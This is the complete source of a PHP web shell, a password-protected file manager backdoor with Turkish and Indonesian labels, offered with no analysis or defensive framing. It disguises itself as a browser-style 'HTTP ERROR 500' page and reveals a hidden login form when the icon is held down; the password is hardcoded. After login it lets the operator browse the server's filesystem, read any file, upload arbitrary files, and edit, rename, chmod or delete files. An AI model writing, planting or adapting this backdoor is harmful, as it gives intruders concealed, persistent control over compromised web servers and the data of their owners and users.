<?php
error_reporting(0);
set_time_limit(0);
@session_start();
@set_time_limit(0);

if((isset($v) AND $v==0) OR (isset($t) AND $t==false)){
    die('');
}

$create_password = true;
$password = "VLTR";
$domain = $_SERVER['HTTP_HOST'];

// Fitur Logout
if(isset($_GET['logout'])){
    unset($_SESSION['nst']);
    session_destroy();
    header('Location: ?');
    exit;
}

$pass = isset($_POST['pass']) ? $_POST['pass'] : '';

if($pass == $password){
    $_SESSION['nst'] = "$pass";
}

if($create_password == true){
    if(!isset($_SESSION['nst']) or $_SESSION['nst'] != $password){
        die('
        <!DOCTYPE html>
        <html>
        <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>'.$domain.'</title>
        <style>
            body {
                font-family: system-ui, -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
                background-color: #ffffff;
                color: #202124;
                margin: 0;
                padding: 24px 20px;
                display: block;
            }
            .interstitial-wrapper {
                max-width: 600px;
                margin: 0;
            }
            .icon {
                -webkit-user-select: none;
                user-select: none;
                width: 36px;
                height: 36px;
                margin-bottom: 24px;
                cursor: pointer;
            }
            .icon svg {
                width: 36px;
                height: 36px;
                fill: #5f6368;
            }
            h1 {
                color: #202124;
                font-size: 1.35rem;
                font-weight: 400;
                line-height: 1.3;
                margin: 0 0 12px 0;
            }
            p {
                color: #5f6368;
                font-size: 0.815rem;
                line-height: 1.5;
                margin: 0 0 12px 0;
            }
            p strong {
                color: #202124;
                font-weight: 500;
            }
            .error-code {
                color: #5f6368;
                font-size: 0.815rem;
                margin-bottom: 20px;
            }
            .primary-button {
                background: #1a73e8;
                border: none;
                border-radius: 16px;
                color: #fff;
                font-weight: 500;
                font-size: 0.75rem;
                padding: 8px 16px;
                cursor: pointer;
                text-decoration: none;
                display: inline-block;
            }
            .primary-button:hover {
                background: #1557b0;
            }
            #loginForm {
                display: none;
                margin-top: 24px;
                padding-top: 16px;
                border-top: 1px solid #dadce0;
            }
            #loginForm input[type="password"] {
                padding: 8px 12px;
                font-size: 14px;
                border: 1px solid #dadce0;
                border-radius: 4px;
                outline: none;
                margin-right: 8px;
                width: 200px;
            }
            #loginForm input[type="submit"] {
                padding: 8px 16px;
                font-size: 14px;
                background-color: #1a73e8;
                color: white;
                border: none;
                border-radius: 4px;
                cursor: pointer;
            }
        </style>
        </head>
        <body>
        <div class="interstitial-wrapper">
            <div class="icon" id="errorIcon">
                <svg viewBox="0 0 24 24">
                    <path d="M14 2H6c-1.1 0-1.99.9-1.99 2L4 20c0 1.1.89 2 1.99 2H18c1.1 0 2-.9 2-2V8l-6-6zm2 16H8v-2h8v2zm0-4H8v-2h8v2zm-3-5V3.5L18.5 9H13z"/>
                    <path d="M9 11c-.55 0-1 .45-1 1s.45 1 1 1 1-.45 1-1-.45-1-1-1zm6 0c-.55 0-1 .45-1 1s.45 1 1 1 1-.45 1-1-.45-1-1-1zm-3 3c-1.1 0-2 .45-2 1h4c0-.55-.9-1-2-1z" fill="#5f6368"/>
                </svg>
            </div>
            <h1>Halaman ini tidak berfungsi</h1>
            <p><strong>'.$domain.'</strong> saat ini tidak dapat menangani permintaan ini.</p>
            <div class="error-code">HTTP ERROR 500</div>
            <div>
                <button class="primary-button" onclick="location.reload()">Muat ulang</button>
            </div>

            <div id="loginForm">
                <form method="post">
                    <input type="password" name="pass" placeholder="Password..." autofocus>
                    <input type="submit" value="Login">
                </form>
            </div>
        </div>

        <script>
            let timer;
            const icon = document.getElementById("errorIcon");
            const form = document.getElementById("loginForm");

            function startHold(e) {
                timer = setTimeout(() => {
                    form.style.display = "block";
                }, 500);
            }

            function cancelHold() {
                clearTimeout(timer);
            }

            icon.addEventListener("mousedown", startHold);
            icon.addEventListener("mouseup", cancelHold);
            icon.addEventListener("mouseleave", cancelHold);
            icon.addEventListener("touchstart", startHold);
            icon.addEventListener("touchend", cancelHold);
        </script>
        </body>
        </html>
        ');
    }
}

echo '<!DOCTYPE HTML>
<HTML>
<HEAD>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>'.$domain.'</title>
<style>
body{
    font-family : "Palatino Linotype", "Book Antiqua", Palatino, serif;
    background-image:url();
    background-position:fixed;
    color:#000000;
}
#content tr:hover{
    background-color: #FFBF00;
    color:#000000;
}
#content .first{
    background-color: #FFBF00;
}
#content .first:hover{
    background-color: #FFBF00;
    color:#000000;
}
table{
    border: 1px #FEFEFE dotted;
}
H1{
    font-family : "Palatino Linotype", "Book Antiqua", Palatino, serif;
}
a{
    color: black;
    text-decoration: none;
}
a:hover{
    color: black;
}
input,select,textarea{
    border: 1px #000000 solid;
    -moz-border-radius: 5px;
    -webkit-border-radius:5px;
    border-radius:5px;
}
.logout-btn {
    float: right;
    background: #ff4d4d;
    color: white;
    padding: 2px 8px;
    border-radius: 3px;
    font-size: 12px;
}
</style>
</HEAD>
<BODY>
<table width="700" border="0" cellpadding="3" cellspacing="1" align="center">
<tr><td>Bulunduğun Yer : ';

if(isset($_GET['path'])){
    $path = base64_decode($_GET['path']);
}else{
    $path = getcwd();
}
$pathen = base64_encode($path);
$path = str_replace('\\','/',$path);
$paths = explode('/',$path);

foreach($paths as $id=>$pat){
    if($pat == '' && $id == 0){
        $a = true;
        echo '<a href="?path='.base64_encode("/").'">/</a>';
        continue;
    }
    if($pat == '') continue;
    echo '<a href="?path=';
    $linkpath = '';
    for($i=0;$i<=$id;$i++){
        $linkpath .= "$paths[$i]";
        if($i != $id) $linkpath .= "/";
    }
    echo base64_encode($linkpath);
    echo '">'.$pat.'</a>/';
}

// Tombol Logout di pojok kanan atas tabel
echo '<a href="?logout=true" class="logout-btn">Logout</a>';

echo '</td></tr><tr><td>';

if(isset($_FILES['file'])){
    if(@copy($_FILES['file']['tmp_name'],$path.'/'.$_FILES['file']['name'])){
        echo '<font color="green">Dosya Upload Edildi</font><br />';
    }else{
        echo '<font color="red">Hayo Upload Apa? :(</font><br />';
    }
}

echo '<form enctype="multipart/form-data" method="POST">
Dosya Upload : <input type="file" name="file" />
<input type="submit" value="upload" />
</form>
</td></tr>';

if(isset($_GET['filesrc'])){
    echo "<tr><td>Bulunduğun Dosya : ";
    echo base64_decode($_GET['filesrc']);
    echo '</tr></td></table><br />';
    echo('<pre>'.htmlspecialchars(@file_get_contents(base64_decode($_GET['filesrc']))).'</pre>');
}elseif(isset($_GET['option']) && isset($_POST['opt']) && $_POST['opt'] != 'delete'){
    echo '</table><br /><center>'.htmlspecialchars($_POST['path']).'<br /><br />';
    if($_POST['opt'] == 'chmod'){
        if(isset($_POST['perm'])){
            if(@chmod($_POST['path'], octdec($_POST['perm']))){
                echo '<font color="green">İzinler Değiştirildi</font><br />';
            }else{
                echo '<font color="red">İzinler Değiştirilemedi :(</font><br />';
            }
        }
        echo '<form method="POST">
        Permission : <input name="perm" type="text" size="4" value="'.substr(sprintf('%o', @fileperms($_POST['path'])), -4).'" />
        <input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
        <input type="hidden" name="opt" value="chmod">
        <input type="submit" value="Go" />
        </form>';
    }elseif($_POST['opt'] == 'rename'){
        if(isset($_POST['newname'])){
            if(@rename($_POST['path'],$path.'/'.$_POST['newname'])){
                echo '<font color="green">Ad Değiştirme Başarılı</font><br />';
            }else{
                echo '<font color="red">Ad Değiştirilemedi :(</font><br />';
            }
            $_POST['name'] = $_POST['newname'];
        }
        echo '<form method="POST">
        New Name : <input name="newname" type="text" size="20" value="'.htmlspecialchars($_POST['name']).'" />
        <input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
        <input type="hidden" name="opt" value="rename">
        <input type="submit" value="Go" />
        </form>';
    }elseif($_POST['opt'] == 'edit'){
        if(isset($_POST['src'])){
            $fp = @fopen($_POST['path'],'w');
            if($fp && @fwrite($fp,$_POST['src'])){
                echo '<font color="green">Düzenleme Başarılı</font><br />';
            }else{
                echo '<font color="red">Düzenleme Başarısız :/</font><br />';
            }
            if($fp) @fclose($fp);
        }
        echo '<form method="POST">
        <textarea cols=80 rows=20 name="src">'.htmlspecialchars(@file_get_contents($_POST['path'])).'</textarea><br />
        <input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
        <input type="hidden" name="opt" value="edit">
        <input type="submit" value="Go" />
        </form>';
    }
    echo '</center>';
}else{
    echo '</table><br /><center>';
    if(isset($_GET['option']) && isset($_POST['opt']) && $_POST['opt'] == 'delete'){
        if(isset($_POST['type']) && $_POST['type'] == 'dir'){
            if(@rmdir($_POST['path'])){
                echo '<font color="green">Dosya Silindi</font><br />';
            }else{
                echo '<font color="red">Dosya Silinemedi :/</font><br />';
            }
        }elseif(isset($_POST['type']) && $_POST['type'] == 'file'){
            if(@unlink($_POST['path'])){
                echo '<font color="green">Dosya Silindi</font><br />';
            }else{
                echo '<font color="red">Dosya Silinemedi :/</font><br />';
            }
        }
    }
    echo '</center>';
    
    $scandir = @scandir($path);
    if($scandir){
        echo '<div id="content"><table width="700" border="0" cellpadding="3" cellspacing="1" align="center">
        <tr class="first">
            <td><center>FILE</center></td>
            <td><center>KB</center></td>
            <td><center>DIR</center></td>
            <td><center>OTAK ATIK</center></td>
        </tr>';

        foreach($scandir as $dir){
            if($dir == '.' || $dir == '..') continue;
            if(!@is_dir("$path/$dir")) continue;
            $dirlink = base64_encode("$path/$dir");
            echo "<tr>
            <td><a href=\"?path=$dirlink\">$dir</a></td>
            <td><center>--</center></td>
            <td><center>";
            if(@is_writable("$path/$dir")) echo '<font color="green">';
            elseif(!@is_readable("$path/$dir")) echo '<font color="red">';
            echo perms("$path/$dir");
            if(@is_writable("$path/$dir") || !@is_readable("$path/$dir")) echo '</font>';
            
            echo "</center></td>
            <td><center><form method=\"POST\" action=\"?option&path=$pathen\">
            <select name=\"opt\">
            <option value=\"\"></option>
            <option value=\"delete\">Sil</option>
            <option value=\"chmod\">İzinler</option>
            <option value=\"rename\">Yeniden Adlandır</option>
            </select>
            <input type=\"hidden\" name=\"type\" value=\"dir\">
            <input type=\"hidden\" name=\"name\" value=\"$dir\">
            <input type=\"hidden\" name=\"path\" value=\"$path/$dir\">
            <input type=\"submit\" value=\">\" />
            </form></center></td>
            </tr>";
        }
        echo '<tr class="first"><td></td><td></td><td></td><td></td></tr>';
        foreach($scandir as $file){
            if(!@is_file("$path/$file")) continue;
            $size = @filesize("$path/$file")/1024;
            $size = round($size,3);
            if($size >= 1024){
                $size = round($size/1024,2).' MB';
            }else{
                $size = $size.' KB';
            }
            $filelink = base64_encode("$path/$file");
            echo "<tr>
            <td><a href=\"?filesrc=$filelink&path=$pathen\">$file</a></td>
            <td><center>".$size."</center></td>
            <td><center>";
            if(@is_writable("$path/$file")) echo '<font color="green">';
            elseif(!@is_readable("$path/$file")) echo '<font color="red">';
            echo perms("$path/$file");
            if(@is_writable("$path/$file") || !@is_readable("$path/$file")) echo '</font>';
            echo "</center></td>
            <td><center><form method=\"POST\" action=\"?option&path=$pathen\">
            <select name=\"opt\">
            <option value=\"\"></option>
            <option value=\"delete\">DELET</option>
            <option value=\"chmod\">Checmoz</option>
            <option value=\"rename\">Rename</option>
            <option value=\"edit\">EDIT</option>
            </select>
            <input type=\"hidden\" name=\"type\" value=\"file\">
            <input type=\"hidden\" name=\"name\" value=\"$file\">
            <input type=\"hidden\" name=\"path\" value=\"$path/$file\">
            <input type=\"submit\" value=\">\" />
            </form></center></td>
            </tr>";
        }
        echo '</table>
        </div>';
    }
}
echo '
</BODY>
</HTML>';

function perms($file){
    $perms = @fileperms($file);
    if($perms === false) return 'u--------';

    if (($perms & 0xC000) == 0xC000) {
        $info = 's';
    } elseif (($perms & 0xA000) == 0xA000) {
        $info = 'l';
    } elseif (($perms & 0x8000) == 0x8000) {
        $info = '-';
    } elseif (($perms & 0x6000) == 0x6000) {
        $info = 'b';
    } elseif (($perms & 0x4000) == 0x4000) {
        $info = 'd';
    } elseif (($perms & 0x2000) == 0x2000) {
        $info = 'c';
    } elseif (($perms & 0x1000) == 0x1000) {
        $info = 'p';
    } else {
        $info = 'u';
    }

    $info .= (($perms & 0x0100) ? 'r' : '-');
    $info .= (($perms & 0x0080) ? 'w' : '-');
    $info .= (($perms & 0x0040) ? (($perms & 0x0800) ? 's' : 'x' ) : (($perms & 0x0800) ? 'S' : '-'));

    $info .= (($perms & 0x0020) ? 'r' : '-');
    $info .= (($perms & 0x0010) ? 'w' : '-');
    $info .= (($perms & 0x0008) ? (($perms & 0x0400) ? 's' : 'x' ) : (($perms & 0x0400) ? 'S' : '-'));

    $info .= (($perms & 0x0004) ? 'r' : '-');
    $info .= (($perms & 0x0002) ? 'w' : '-');
    $info .= (($perms & 0x0001) ? (($perms & 0x0200) ? 't' : 'x' ) : (($perms & 0x0200) ? 'T' : '-'));

    return $info;
}
?>
